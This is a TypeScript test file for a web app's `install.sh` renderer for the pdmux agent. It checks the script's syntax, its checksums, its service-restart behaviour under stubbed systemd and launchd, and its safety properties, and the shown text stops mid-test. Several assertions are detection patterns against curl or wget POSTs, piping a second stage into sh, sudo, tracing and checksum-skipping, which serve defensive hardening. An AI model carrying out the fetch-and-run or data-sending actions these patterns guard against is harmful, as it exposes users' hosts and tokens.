/**
 * The public installer: `GET /install.sh` and the renderer behind it.
 *
 * Everything here is offline and nothing is installed. The script is checked as a
 * DOCUMENT (`sh -n`, `shellcheck -s sh`, and assertions about what it may and may
 * not contain), because the interesting failures are all things that would be baked
 * into a file somebody else pipes into `sh`. What it does when an install fails is
 * the one thing that is run: in a folder of its own, with stubs for the download and
 * the service manager (`reinstall`).
 */

import { spawnSync } from "node:child_process";
import { createHash } from "node:crypto";
import { chmodSync, existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, statSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { dirname, join } from "node:path";
import { afterAll, afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { compareVersionStrings, parseSemver } from "@pdmux/protocol/semver";
import { isPublicPath } from "../src/lib/server/guards";
import {
  InstallScriptRenderError,
  isValidInstallScriptOrigin,
  renderInstallScript,
  renderUnavailableScript,
  type InstallScriptArtifact,
} from "../src/lib/server/install-script/render";
import type { AgentReleaseLookup, AgentReleaseSource } from "../src/lib/server/install-script/manifest";

// The route reads the published release from the filesystem, which is a gitignored
// build artifact (`bun run build:agent`) and therefore absent on a clean checkout.
// Stubbing the lookup is what makes the route's own behaviour — origin resolution,
// headers, degraded mode — assertable in both worlds. The real lookup is exercised
// at the bottom of this file through its injected source, with no mocking at all.
const lookup = vi.hoisted(() => ({ current: null as AgentReleaseLookup | null }));
vi.mock("$lib/server/install-script/manifest", () => ({
  loadAgentRelease: (): AgentReleaseLookup => lookup.current ?? { release: null, reason: "no release" },
}));

const { GET } = await import("../src/routes/install.sh/+server");
const { loadAgentRelease } = await vi.importActual<typeof import("../src/lib/server/install-script/manifest")>(
  "../src/lib/server/install-script/manifest",
);

const VERSION = "0.1.0";
const ARTIFACTS: InstallScriptArtifact[] = [
  {
    os: "linux",
    arch: "amd64",
    path: `/agent/${VERSION}/pdmux-agent-linux-amd64`,
    sha256: "ea09e960b04826c22f13315f768983e39901e00a0c98cf3036f4c41d00ad67b7",
  },
  {
    os: "linux",
    arch: "arm64",
    path: `/agent/${VERSION}/pdmux-agent-linux-arm64`,
    sha256: "ba1458dfa4e54dbeae4bb5a6bd333afd289c3ae3059bc9f135fc8b59f0cf0b52",
  },
  {
    os: "darwin",
    arch: "amd64",
    path: `/agent/${VERSION}/pdmux-agent-darwin-amd64`,
    sha256: "769398e19c8c492fa69d3b84e7cf6acde9d4c99c30b977f9848c894d39174b09",
  },
  {
    os: "darwin",
    arch: "arm64",
    path: `/agent/${VERSION}/pdmux-agent-darwin-arm64`,
    sha256: "f1c36e3d1414de70e688073dd464734ccf8044e343abb3c1e2ab3381dba713c0",
  },
];

const ORIGIN = "https://pdmux.example.com";
const script = (over: Partial<Parameters<typeof renderInstallScript>[0]> = {}): string =>
  renderInstallScript({ origin: ORIGIN, version: VERSION, artifacts: ARTIFACTS, ...over });

describe("installer protocol boundary", () => {
  it("loads SemVer helpers without importing the protocol schema graph", () => {
    expect(parseSemver("1.2.3")).toMatchObject({ major: 1, minor: 2, patch: 3 });
    expect(compareVersionStrings("1.2.4", "1.2.3")).toBe(1);
  });

  it("keeps the installer reachable while the backend is unavailable", () => {
    expect(isPublicPath("/install.sh")).toBe(true);
  });
});

// ---------------------------------------------------------------------------
// Shell tooling
// ---------------------------------------------------------------------------

const scratch = mkdtempSync(join(tmpdir(), "pdmux-install-script-"));
afterAll(() => rmSync(scratch, { recursive: true, force: true }));
/** The folders of the test that runs, gone when it is over, also when it failed. */
const folders: string[] = [];
function folder(prefix: string): string {
  const path = mkdtempSync(join(tmpdir(), prefix));
  folders.push(path);
  return path;
}
afterEach(() => {
  for (const path of folders.splice(0)) rmSync(path, { recursive: true, force: true });
});
let written = 0;

function toFile(text: string): string {
  written += 1;
  const path = join(scratch, `install-${written}.sh`);
  writeFileSync(path, text);
  return path;
}

/** `shellcheck` on PATH, or wherever $SHELLCHECK points (a package runner may cache it outside PATH). */
const SHELLCHECK = process.env["SHELLCHECK"] ?? "shellcheck";
const hasShellcheck = spawnSync(SHELLCHECK, ["--version"], { encoding: "utf8" }).status === 0;

// ---------------------------------------------------------------------------

describe("[TC-PDWEB-005] rendered install script", () => {
  it("[TC-PDWEB-005] parses as POSIX sh", () => {
    const result = spawnSync("sh", ["-n", toFile(script())], { encoding: "utf8" });
    expect(result.stderr).toBe("");
    expect(result.status).toBe(0);
  });

  it.skipIf(!hasShellcheck)("[TC-PDWEB-005] passes shellcheck -s sh with no findings", () => {
    const result = spawnSync(SHELLCHECK, ["-s", "sh", toFile(script())], { encoding: "utf8" });
    expect(result.stdout).toBe("");
    expect(result.status).toBe(0);
  });

  it("[TC-PDWEB-005] opens with the shebang, set -eu and umask 077 — in that order", () => {
    // umask is third because every file this script can create is created below it.
    // A later umask is a window in which the download or the .bak copy lands with
    // the ambient mode of whatever account ran the one-liner.
    const lines = script().split("\n");
    expect(lines[0]).toBe("#!/bin/sh");
    expect(lines[1]).toBe("set -eu");
    expect(lines[2]).toBe("umask 077");
  });

  it("[TC-PDWEB-005] bakes the origin, the version and every checksum", () => {
    const text = script();
    expect(text).toContain(`PDMUX_ORIGIN='${ORIGIN}'`);
    expect(text).toContain(`PDMUX_AGENT_VERSION='${VERSION}'`);
    for (const artifact of ARTIFACTS) {
      expect(text).toContain(`    ${artifact.os}-${artifact.arch})`);
      expect(text).toContain(`artifact_path='${artifact.path}'`);
      expect(text).toContain(`artifact_sha256='${artifact.sha256}'`);
    }
    // The placeholder target from the template must be gone, or an unlisted
    // platform would resolve to a build that was never published.
    expect(text).not.toContain("/agent/0.0.0/");
    expect(text).not.toContain("@@");
  });

  it("[TC-PDWEB-005] refuses every unsupported target rather than substituting one", () => {
    const text = script({ artifacts: [ARTIFACTS[0] as InstallScriptArtifact] });
    // One published arm plus the catch-all. `return 1` is what the caller turns
    // into exit 3 — never a fallback to some other architecture's binary.
    expect(text).toContain("    linux-amd64)");
    expect(text).not.toContain("    linux-arm64)");
    expect(text).toMatch(/\*\)\n\s+return 1\n/);
  });

  it("[TC-PDAGENT-412] --no-hooks reaches the installer, and is refused where it would be dropped", () => {
    const text = script();
    // The enrolment block, with the binary replaced by one that prints its arguments (root's copy is the binary
    // itself unless the upgrade is guarded).
    const start = text.indexOf("  install_status=0");
    const block = text.slice(start, text.indexOf('case "$install_status"', start));
    expect(block).toContain("--no-hooks");
    const run = (hooks: number, user: number): string =>
      spawnSync("sh", ["-euc", `root_copy=echo server=s code=c with_hooks=${hooks} user_install=${user}\n${block}`], { encoding: "utf8" }).stdout.trim();
    expect(run(1, 0)).toBe("install --server s --code c");
    expect(run(1, 1)).toBe("install --server s --user --code c");
    expect(run(0, 0)).toBe("install --server s --no-hooks --code c");
    expect(run(0, 1)).toBe("install --server s --user --no-hooks --code c");

    const home = folder("pdmux-install-home-");
    mkdirSync(join(home, ".config", "pdmux"), { recursive: true });
    writeFileSync(join(home, ".config", "pdmux", "agent.json"), "{}\n");
    const refused = spawnSync("sh", [toFile(text), "--user", "--no-service", "--no-hooks"], {
      encoding: "utf8",
      env: { ...process.env, HOME: home, PDMUX_CODE: "" },
    });
    expect(refused.status).toBe(2);
    expect(refused.stderr).toContain('"hooks": false');
  });

  /**
   * The whole script against a home of its own: every program it would reach for that does something outside that
   * folder (the download, the service manager) is a stub that comes first on PATH, and the agents are small scripts.
   */
  function reinstall(manager: "systemd" | "launchd", enroll: number, over: { startFails?: boolean; newRuns?: boolean; code?: boolean; registerFails?: boolean; noService?: boolean; idle?: boolean; unit?: boolean; doctor?: number; service?: Service } = {}) {
    const home = folder("pdmux-reinstall-");
    const bin = join(home, "stubs");
    const log = join(home, "log");
    mkdirSync(bin);
    const stub = (path: string, body: string) => writeFileSync(path, `#!/bin/sh\n${body}\n`, { mode: 0o755 });
    const fresh = join(home, "fresh");
    stub(fresh, `case "$1" in --version) exit ${over.newRuns === false ? 1 : 0} ;; install) echo "new install" >> "${log}"; exit ${enroll} ;; doctor) exit ${over.doctor ?? 0} ;; esac`);
    if (over.unit) {
      const unit = join(home, manager === "systemd" ? ".config/systemd/user/pdmux-agent.service" : "Library/LaunchAgents/dev.pdmux.agent.plist");
      mkdirSync(dirname(unit), { recursive: true });
      writeFileSync(unit, "");
    }
    const target = join(home, ".local/bin/pdmux-agent");
    mkdirSync(join(home, ".local/bin"), { recursive: true });
    stub(target, "echo old");
    mkdirSync(join(home, ".config/pdmux"), { recursive: true });
    writeFileSync(join(home, ".config/pdmux/agent.json"), over.service?.config ?? "{}");
    stub(join(bin, "uname"), `[ "$1" = -s ] && echo ${manager === "systemd" ? "Linux" : "Darwin"} || echo x86_64`);
    stub(join(bin, "curl"), `while [ $# -gt 0 ]; do [ "$1" = -o ] && cp "${fresh}" "$2"; shift; done`);
    const answers = `case " $* " in ${over.idle ? `*" is-active "*|*" print "*) exit 3 ;;` : ""} ${over.startFails ? `*" start "*|*" bootstrap "*) exit 1 ;;` : ""} ${over.registerFails ? `*" enable "*|*" kickstart "*) exit 1 ;;` : ""} esac; exit 0`;
    stub(join(bin, manager === "systemd" ? "systemctl" : "launchctl"), `${manager === "systemd" ? systemd(home, over.service) : ""}\necho "$*" >> "${log}"; ${answers}`);
    const sha256 = createHash("sha256").update(readFileSync(fresh)).digest("hex");
    const path = `/agent/${VERSION}/pdmux-agent-test`;
    const text = script({ artifacts: [{ os: "linux", arch: "amd64", path, sha256 }, { os: "darwin", arch: "amd64", path, sha256 }] }).replace("PROC_DIR='/proc'", `PROC_DIR='${home}/proc'`);
    const ran = spawnSync("sh", [toFile(text), "--user", ...(over.code === false ? [] : ["--code", "pdmxe_TEST"]), ...(over.noService ? ["--no-service"] : []), ...(over.service?.options ?? [])], { encoding: "utf8", env: { HOME: home, PATH: `${bin}:/usr/bin:/bin`, TMPDIR: home } });
    const calls = readFileSync(log, "utf8").trim().split("\n").map((line) => line.replace(/gui\/\d+/, "gui").replace(home, "~"));
    const told = ran.stdout.replaceAll(home, "~").replace(/gui\/\d+/, "gui");
    return { status: ran.status, said: ran.stderr.replaceAll(home, "~"), told, calls, home, binary: readFileSync(target, "utf8").includes("echo old") ? "old" : "new" };
  }

  /** The user service of a host: its files by name, what runs in it, and how its systemd fails. */
  interface Service {
    /** Under ~/.config/systemd/user. The unit itself is `pdmux-agent.service`. */
    files: Record<string, string>;
    processes?: Process[];
    config?: string;
    options?: string[];
    reloadFails?: boolean;
    /** A setting from a place that is in none of the files. */
    inForce?: string;
  }
  interface Process { pid: number; name: string; parent: number; argv: string[]; state?: string; unit?: string }

  /**
   * What the script uses of systemd, as systemd does it: `show` prints what was loaded and only the properties asked
   * for, files count from `daemon-reload` on, the last value wins with the drop-ins in the order of their names, and a
   * stop ends everything in the unit's cgroup unless KillMode=process is in force. Reading is not in the log.
   */
  function systemd(home: string, service: Service = { files: {}, inForce: "KillMode=process" }): string {
    const folder = join(home, ".config/systemd/user");
    for (const [name, text] of Object.entries(service.files)) {
      mkdirSync(dirname(join(folder, name)), { recursive: true });
      writeFileSync(join(folder, name), text);
    }
    const group = "/user.slice/user-1000.slice/user@1000.service/app.slice/pdmux-agent.service";
    for (const { pid, name, parent, argv, state, unit } of service.processes ?? []) {
      mkdirSync(join(home, "proc", `${pid}`), { recursive: true });
      writeFileSync(join(home, "proc", `${pid}`, "cgroup"), `0::${unit ?? group}\n`);
      writeFileSync(join(home, "proc", `${pid}`, "stat"), `${pid} (${name}) ${state ?? "S"} ${parent} ${pid} ${pid} 0 -1 4194560\n`);
      writeFileSync(join(home, "proc", `${pid}`, "cmdline"), argv.map((word) => `${word}\0`).join(""));
    }
    const load = `load() {
  set -- "${folder}/pdmux-agent.service"; for f in "${folder}"/pdmux-agent.service.d/*.conf; do [ -f "$f" ] && set -- "$@" "$f"; done
  last() { key=$1; shift; { cat "$@" 2>/dev/null; echo "${service.inForce ?? ""}"; } | sed -n "s/^$key=//p" | tail -n 1; }
  kill=$(last KillMode "$@"); oom=$(last OOMPolicy "$@"); unit=$1; shift
  printf '%s\\n' "OOMPolicy=\${oom:-stop}" "KillMode=\${kill:-control-group}" "ControlGroup=${group}" "FragmentPath=$unit" "DropInPaths=$*" > "${home}/loaded"
}
[ -e "${home}/loaded" ] || load`;
    return `${load}
case "$2" in
  show) for p; do grep "^$p=" "${home}/loaded"; done; exit 0 ;;
  daemon-reload) ${service.reloadFails ? `echo "$*" >> "${home}/log"; exit 1` : "load"} ;;
  stop) grep -qx KillMode=process "${home}/loaded" || echo "sessions ended" >> "${home}/log" ;;
esac`;
  }

  it("[TC-PDAGENT-477] starts the agent that ran before when the install is refused, and says so", () => {
    for (const [enroll, status] of [[3, 5], [4, 5], [5, 5], [2, 2], [1, 1], [9, 5]] as const) {
      const run = reinstall("systemd", enroll);
      expect([run.status, run.binary], run.said).toEqual([status, "old"]);
      expect(run.calls).toEqual(["--user is-active --quiet pdmux-agent.service", "--user stop pdmux-agent.service", "new install", "--user start pdmux-agent.service"]);
      expect(run.said).toContain("pdmux-agent.service, which ran before, was started again");
    }
    const mac = reinstall("launchd", 3);
    expect([mac.status, mac.binary, mac.calls.at(-1)], mac.said).toEqual([5, "old", "bootstrap gui ~/Library/LaunchAgents/dev.pdmux.agent.plist"]);
    expect(mac.said).toContain("dev.pdmux.agent, which ran before, was started again");
  });

  it("[TC-PDAGENT-477] does so after any other failure too, and says how to start it when that fails", () => {
    const broken = reinstall("systemd", 0, { newRuns: false });
    expect([broken.status, broken.binary, broken.calls.at(-1)], broken.said).toEqual([1, "old", "--user start pdmux-agent.service"]);
    // Enrolled: the configuration is the new one's, so the new binary is what is started.
    const unregistered = reinstall("systemd", 0, { registerFails: true });
    expect([unregistered.status, unregistered.binary, unregistered.calls.at(-1)], unregistered.said).toEqual([6, "new", "--user start pdmux-agent.service"]);
    const stuck = reinstall("systemd", 3, { startFails: true });
    expect(stuck.status).toBe(5);
    expect(stuck.said).toContain("could not be started again; start it with: systemctl --user start pdmux-agent.service");
    expect(stuck.said).not.toContain("was started again");
  });

  it("[TC-PDAGENT-478] with --no-service a service that ran goes on with the new agent, and none is registered", () => {
    for (const code of [true, false]) {
      const run = reinstall("systemd", 0, { noService: true, code });
      expect([run.status, run.binary], run.said).toEqual([0, "new"]);
      expect(run.calls).toEqual(["--user is-active --quiet pdmux-agent.service", "--user stop pdmux-agent.service", ...(code ? ["new install"] : []), "--user start pdmux-agent.service"]);
      expect(run.said).toBe("");
    }
    const mac = reinstall("launchd", 0, { noService: true });
    expect([mac.status, mac.binary, mac.calls.at(-1)], mac.said).toEqual([0, "new", "bootstrap gui ~/Library/LaunchAgents/dev.pdmux.agent.plist"]);
    expect(mac.calls.some((call) => call.startsWith("kickstart"))).toBe(false);
  });

  it("[TC-PDAGENT-478] with --no-service nothing is started where nothing ran", () => {
    for (const manager of ["systemd", "launchd"] as const) {
      const run = reinstall(manager, 0, { noService: true, idle: true });
      expect([run.status, run.binary], run.said).toEqual([0, "new"]);
      expect(run.calls.filter((call) => /\bstart\b|stop|enable|bootstrap|bootout|kickstart/.test(call))).toEqual([]);
      expect(run.said).toBe("");
    }
  });

  it("[TC-PDAGENT-478] with --no-service a service that does not start again is said, with the command that starts it", () => {
    const run = reinstall("systemd", 0, { noService: true, startFails: true });
    expect([run.status, run.binary], run.said).toEqual([6, "new"]);
    expect(run.said).toContain("pdmux-agent.service, which ran before, could not be started again; start it with: systemctl --user start pdmux-agent.service");
    expect(run.calls.filter((call) => / start /.test(` ${call} `))).toHaveLength(1);
  });

  it("[TC-PDAGENT-477] an install that works starts the new one once and says nothing of the old", () => {
    for (const code of [true, false]) {
      const run = reinstall("systemd", 0, { code });
      expect([run.status, run.binary], run.said).toEqual([0, "new"]);
      expect(run.calls.slice(-2)).toEqual(["--user daemon-reload", "--user enable --now pdmux-agent.service"]);
      expect(run.said).toBe("");
    }
  });

  it("[TC-PDAGENT-492] with --no-service, where nothing runs, it says how to start the agent and not that it is connected", () => {
    const start = {
      systemd: "Start it with: systemctl --user daemon-reload && systemctl --user enable --now pdmux-agent.service",
      launchd: "Start it with: launchctl bootstrap gui ~/Library/LaunchAgents/dev.pdmux.agent.plist",
    };
    for (const manager of ["systemd", "launchd"] as const) {
      const registered = reinstall(manager, 0, { noService: true, idle: true, unit: true });
      expect([registered.status, registered.said]).toEqual([0, ""]);
      expect(registered.told).toContain(start[manager]);
      const bare = reinstall(manager, 0, { noService: true, idle: true });
      expect(bare.told).toContain("Start it under what supervises services here: ~/.local/bin/pdmux-agent run --config ~/.config/pdmux/agent.json");
      for (const run of [registered, bare]) {
        expect(run.told).toContain("is installed and not running yet.");
        expect(run.told).not.toContain("connected");
      }
      const failed = reinstall(manager, 0, { noService: true, idle: true, doctor: 1 });
      expect([failed.status, failed.said]).toEqual([7, "install.sh: pdmux-agent is installed, but 'doctor' reported a problem (above)\n"]);
    }
  });

  it("[TC-PDAGENT-491][TC-PDAGENT-492] it ends with 0 and says connected where it started the agent, or started it again", () => {
    for (const over of [{}, { noService: true }]) {
      const run = reinstall("systemd", 0, over);
      expect([run.status, run.said]).toEqual([0, ""]);
      expect(run.told).toContain("is installed and connected.");
      expect(run.told).not.toContain("Start it");
    }
    const failed = reinstall("systemd", 0, { doctor: 1 });
    expect([failed.status, failed.said]).toEqual([7, "install.sh: pdmux-agent is installed and the service was started, but 'doctor' reported a problem (above)\n"]);
  });

  it("[TC-PDAGENT-549] launchd keeps a newly loaded agent and replaces an older registration", () => {
    const fresh = reinstall("launchd", 0, { idle: true });
    expect(fresh.status, fresh.said).toBe(0);
    expect(fresh.calls.slice(-2)).toEqual([
      "bootstrap gui ~/Library/LaunchAgents/dev.pdmux.agent.plist",
      "kickstart gui/dev.pdmux.agent",
    ]);
    const existing = reinstall("launchd", 0, { startFails: true });
    expect(existing.status, existing.said).toBe(0);
    expect(existing.calls.at(-1)).toBe("kickstart -k gui/dev.pdmux.agent");
    for (const startFails of [false, true]) {
      const failed = reinstall("launchd", 0, { startFails, registerFails: true });
      expect(failed.status, failed.said).toBe(6);
      expect(failed.told).not.toContain("is installed and connected.");
    }
  });

  const oldUnit = "[Unit]\nDescription=pdmux host agent\n\n[Service]\nExecStart=%h/.local/bin/pdmux-agent run\nRestart=always\n";
  const agent: Process = { pid: 100, name: "pdmux-agent", parent: 1, argv: ["/opt/pdmux/bin/pdmux-agent", "run"] };
  const tmuxServer: Process = { pid: 200, name: "tmux: server", parent: 1, argv: ["tmux", "new", "-A", "-s", "work"] };
  const engine: Process = { pid: 300, name: "pdmux-agent-0.1", parent: 1, argv: ["/opt/pdmux/engines/pdmux-agent-0.1.49", "session", "serve", "--root", "/var/lib/pdmux"] };
  const program: Process = { pid: 301, name: "a) S 1 (b", parent: 300, argv: ["bash"] };
  const ownFile = "pdmux-agent.service.d/50-pdmux-agent.conf";
  const inService = (home: string, name: string): string => join(home, ".config/systemd/user", name);
  /** The drop-in the agent writes, read out of the agent. */
  const agentText = (...settings: string[]): string => {
    const source = readFileSync(join(import.meta.dirname, "../../../agent/internal/cli/service_repair.go"), "utf8");
    const head = /const serviceDropInHead = `([^`]+)`/.exec(source)?.[1];
    expect(head).toContain("[Service]\n");
    expect(source).toContain(`const serviceDropIn = "${ownFile.split("/")[1]}"`);
    return head + settings.map((setting) => `${setting}\n`).join("");
  };

  it("[TC-PDAGENT-493] gives an old unit KillMode=process before it stops the service, so that the open sessions go on", () => {
    for (const over of [{}, { code: false }, { noService: true }]) {
      const run = reinstall("systemd", 0, { ...over, service: { files: { "pdmux-agent.service": oldUnit }, processes: [agent, tmuxServer, engine, program] } });
      expect([run.status, run.binary, run.said]).toEqual([0, "new", ""]);
      expect(run.calls.slice(0, 3)).toEqual(["--user is-active --quiet pdmux-agent.service", "--user daemon-reload", "--user stop pdmux-agent.service"]);
      expect(run.calls).not.toContain("sessions ended");
      expect(run.told).toContain(`Gave pdmux-agent.service KillMode=process, so that a stop leaves the sessions that are open here\n    ~/.config/systemd/user/${ownFile}\n`);
      expect(readFileSync(inService(run.home, ownFile), "utf8")).toBe(agentText("OOMPolicy=continue", "KillMode=process"));
      // The script's own umask would leave them to root alone, and systemd and `doctor` read them.
      expect([inService(run.home, dirname(ownFile)), inService(run.home, ownFile)].map((path) => statSync(path).mode & 0o777)).toEqual([0o755, 0o644]);
      expect(readFileSync(inService(run.home, "pdmux-agent.service"), "utf8")).toBe(oldUnit);
    }
  });

  it("[TC-PDAGENT-493] writes only what is missing, and nothing where the service keeps its sessions", () => {
    const cases: Array<[string, Record<string, string>, string | null]> = [
      ["an operator's OOMPolicy", { "pdmux-agent.service": `${oldUnit}OOMPolicy=stop\n` }, agentText("KillMode=process")],
      ["an operator's OOMPolicy that was ours before", { "pdmux-agent.service": oldUnit, [ownFile]: agentText("OOMPolicy=continue"), "pdmux-agent.service.d/60-own.conf": "[Service]\n OOMPolicy = kill\n" }, agentText("KillMode=process")],
      ["half of ours", { "pdmux-agent.service": oldUnit, [ownFile]: agentText("OOMPolicy=continue") }, agentText("OOMPolicy=continue", "KillMode=process")],
      ["a comment, another section and a continued line", { "pdmux-agent.service": `[Install]\nKillMode=mixed\n${oldUnit}#KillMode=mixed\nEnvironment=A=1 \\\nKillMode=mixed\n` }, agentText("OOMPolicy=continue", "KillMode=process")],
      ["a unit that has it", { "pdmux-agent.service": `${oldUnit}KillMode=process\n` }, null],
    ];
    for (const [name, files, text] of cases) {
      const run = reinstall("systemd", 0, { service: { files, processes: [agent, tmuxServer] } });
      expect([run.status, run.said], name).toEqual([0, ""]);
      expect(run.calls, name).not.toContain("sessions ended");
      expect(existsSync(inService(run.home, ownFile)) ? readFileSync(inService(run.home, ownFile), "utf8") : null, name).toBe(text);
      expect(run.calls.slice(0, 3).includes("--user daemon-reload"), name).toBe(text !== null);
    }
  });

  it("[TC-PDAGENT-494] installs nothing where the open sessions would end, says why, and goes on only with --end-sessions", () => {
    const own = "[Service]\nKillMode=mixed\n";
    const files = { "pdmux-agent.service": oldUnit };
    const cases: Array<[string, Service, string]> = [
      ["the unit", { files: { "pdmux-agent.service": `${oldUnit}KillMode=control-group\n` } }, "KillMode=control-group is written in a file of the service"],
      ["a drop-in before ours", { files: { ...files, "pdmux-agent.service.d/10-own.conf": own } }, "KillMode=mixed is written in a file of the service"],
      ["our file, edited", { files: { ...files, [ownFile]: agentText("KillMode=mixed") } }, "KillMode=mixed is written in a file of the service"],
      ["the agent's configuration", { files, config: '{\n  "server": "wss://pdmux.example.com/agent/ws",\n  "serviceRepair" : false\n}\n' }, '"serviceRepair" in ~/.config/pdmux/agent.json says to leave the service alone'],
      ["a folder that cannot be made", { files: { ...files, "pdmux-agent.service.d": "" } }, "~/.config/systemd/user/pdmux-agent.service.d/50-pdmux-agent.conf cannot be written"],
      ["a reload that fails", { files, reloadFails: true }, "systemctl daemon-reload failed"],
      ["a value from elsewhere", { files, inForce: "KillMode=control-group" }, "KillMode=control-group is still in force for it"],
      ["our file, edited elsewhere", { files: { ...files, [ownFile]: agentText("OOMPolicy=continue").replace("serviceRepair", "x") } }, "KillMode=control-group is still in force for it"],
    ];
    for (const [name, service, why] of cases) {
      const processes = [agent, tmuxServer];
      const before = service.files[ownFile];
      for (const code of [true, false]) {
        const run = reinstall("systemd", 0, { code, service: { ...service, processes } });
        expect([run.status, run.binary], `${name}: ${run.said}`).toEqual([8, "old"]);
        expect(run.calls.filter((call) => !call.endsWith("daemon-reload")), name).toEqual(["--user is-active --quiet pdmux-agent.service"]);
        expect(run.said, name).toContain(`stopping pdmux-agent.service would end the sessions that are open on this host, with the programs in them: ${why}\n`);
        expect(run.said).toContain("systemctl --user edit pdmux-agent.service");
        expect(run.said).toContain("run the same command again with --end-sessions");
        expect(run.said).toContain("nothing was installed and no code was used");
        expect(run.said).not.toContain("pdmxe_");
        if (before !== undefined) expect(readFileSync(inService(run.home, ownFile), "utf8")).toBe(before);
      }
      const told = reinstall("systemd", 0, { service: { ...service, processes, options: ["--end-sessions"] } });
      expect([told.binary, told.calls.includes("sessions ended")], `${name}: ${told.said}`).toEqual(["new", true]);
      expect(told.said, name).toContain(`the sessions that are open on this host end now, with the programs in them (${why})`);
      // Nothing is asked where nothing would end.
      const none = reinstall("systemd", 0, { service: { ...service, processes: [agent] } });
      expect([none.binary, none.said.includes("sessions")], name).toEqual(["new", false]);
    }
    // Eight cases, four installer runs each. Measured: 2.6-2.9 s alone, 6.7 s while the whole workspace suite ran beside it
    // (past the 5 s default). The limit leaves room for a busier machine; it does not mean the runs may hang.
  }, 30_000);

  it("[TC-PDAGENT-494] takes a tmux server and an engine with a program for an open session, and nothing else", () => {
    const files = { "pdmux-agent.service": `${oldUnit}KillMode=mixed\n` };
    const status = (...processes: Process[]): number | null => reinstall("systemd", 0, { service: { files, processes: [agent, ...processes] } }).status;
    expect(status(engine, program)).toBe(8);
    expect(status({ ...tmuxServer, name: "tmux" })).toBe(8);
    expect(status(engine)).toBe(0);
    expect(status({ ...tmuxServer, name: "tmux", parent: agent.pid })).toBe(0);
    expect(status({ ...tmuxServer, state: "Z" })).toBe(0);
    expect(status({ ...tmuxServer, unit: "/user.slice/user-1000.slice/session-3.scope" })).toBe(0);
    expect(status({ pid: 400, name: "bash", parent: agent.pid, argv: ["bash"] })).toBe(0);
  });

  it("[TC-PDAGENT-537] takes a detached job for what a stop would end, also with no session open", () => {
    const files = { "pdmux-agent.service": `${oldUnit}KillMode=mixed\n` };
    const job: Process = { pid: 500, name: "pdmux-agent", parent: 1, argv: ["/opt/pdmux/bin/pdmux-agent", "job", "/var/lib/pdmux/jobs/6f9619ff-8b86-4d01-b42d-00cf4fc964ff/0b8d2c4e-51f0-4c8e-9a53-1c2d3e4f5a6b"] };
    const run = (processes: Process[], ...options: string[]) => reinstall("systemd", 0, { service: { files, processes: [agent, ...processes], ...(options.length > 0 ? { options } : {}) } });
    const refused = run([job]);
    expect([refused.status, refused.binary], refused.said).toEqual([8, "old"]);
    expect(refused.said).toContain("stopping pdmux-agent.service would end the jobs that run on this host");
    const told = run([job], "--end-sessions");
    expect([told.binary, told.said.includes("the jobs that run on this host end now")], told.said).toEqual(["new", true]);
    // An open session is said first, and a job that is over or of another unit stops nothing.
    expect(run([job, tmuxServer]).said).toContain("would end the sessions that are open on this host");
    expect(run([{ ...job, state: "Z" }]).status).toBe(0);
    expect(run([{ ...job, unit: "/user.slice/user-1000.slice/session-3.scope" }]).status).toBe(0);
    expect(run([{ pid: 501, name: "sh", parent: agent.pid, argv: ["sh", "job", "/home/me/jobs/nightly"] }]).status).toBe(0);
  });

  it("[TC-PDAGENT-508] under umask 077 every folder it makes for the binary is 0755, and one that was there keeps its mode", () => {
    const text = script();
    const start = text.indexOf('if [ ! -d "$install_dir" ]; then');
    // Up to the guard that decides whose folder it is, which needs the rest of the script.
    const block = text.slice(start, text.indexOf("# Whose folder that is.", start));
    expect(block).toContain("mkdir -p");
    const root = folder("pdmux-install-dirs-");
    const kept = join(root, "kept");
    mkdirSync(kept, { mode: 0o700 });
    chmodSync(kept, 0o700);
    const installDir = join(kept, "usr", "local", "bin");
    const ran = spawnSync("sh", ["-euc", `umask 077\ndie() { echo "$2" >&2; exit "$1"; }\nEX_WRITE=73 dry_run=0 install_dir="$1"\n${block}\numask`, "sh", installDir], { encoding: "utf8" });
    expect(ran.status, ran.stderr).toBe(0);
    // The script's own umask is untouched for everything it writes after this.
    expect(ran.stdout.trim()).toBe("0077");
    const mode = (path: string): number => statSync(path).mode & 0o777;
    expect(mode(kept)).toBe(0o700);
    for (const made of [join(kept, "usr"), join(kept, "usr", "local"), installDir]) expect(mode(made), made).toBe(0o755);
  });

  it("[TC-PDWEB-005] uses no bash-only syntax", () => {
    const text = script();
    const bashisms: Array<[string, RegExp]> = [
      ["[[ ]] test", /\[\[/],
      ["local", /\blocal\s+[A-Za-z_]/],
      ["declare", /\bdeclare\s+-/],
      ["process substitution", /[<>]\(/],
      ["function keyword", /\bfunction\s+[A-Za-z_]\w*\s*[({]/],
      ["echo with flags", /\becho\s+-[eEn]/],
      ["ANSI-C quoting", /\$'/],
      ["indirect expansion", /\$\{!/],
      ["array subscript", /\$\{[A-Za-z_]\w*\[/],
      ["source builtin", /(?:^|\s)source\s+[./$]/m],
      ["bash shebang", /#!.*\bbash\b/],
    ];
    for (const [name, pattern] of bashisms) {
      expect(text, `rendered script must not use ${name}`).not.toMatch(pattern);
    }
  });

  it("[TC-PDWEB-005] never leaks the enrollment code and never turns on tracing", () => {
    const text = script();
    // Tracing would put the code — which is on this script's own command line —
    // into every log that captures stderr.
    expect(text).not.toMatch(/^\s*set\s+-[a-z]*x/m);
    // The code is passed to exactly one process. It is never printed, never
    // redirected into a file, and never interpolated into a unit or a plist.
    expect(text).not.toMatch(/(?:echo|printf|logger|tee)[^\n]*\$\{?code\b/);
    expect(text).not.toMatch(/\$\{?code\}?"?\s*>/);
    // And the script never does the exchange itself: no POST, so the long-lived
    // host token can never pass through the shell (and there is no POST for `-L`
    // to replay onto another host).
    expect(text).not.toMatch(/\bcurl\b[^\n]*(?:-X\s+POST|--request\s+POST|--data\b|-d\s)/);
    expect(text).not.toMatch(/\bwget\b[^\n]*--post/);
    // Nothing here escalates on its own initiative; the refusal prints advice.
    expect(text).not.toMatch(/^\s*sudo\s/m);
    // There is no way to opt out of verification.
    expect(text).not.toMatch(/skip-checksum|no-verify|insecure/i);
    // No second stage is piped into a shell.
    expect(text).not.toMatch(/\|\s*(?:sudo\s+)?(?:sh|bash)\b(?!\s*-s\s+--\s+--code)/);
  });

  it("[TC-PDWEB-005] downloads into the destination directory and replaces by rename", () => {
    const text = script();
    // A temp file elsewhere would put the rename across a filesystem boundary,
    // where it stops being atomic; writing over a running executable is ETXTBSY.
    // On a guarded upgrade that directory is root's, where root keeps its own copy.
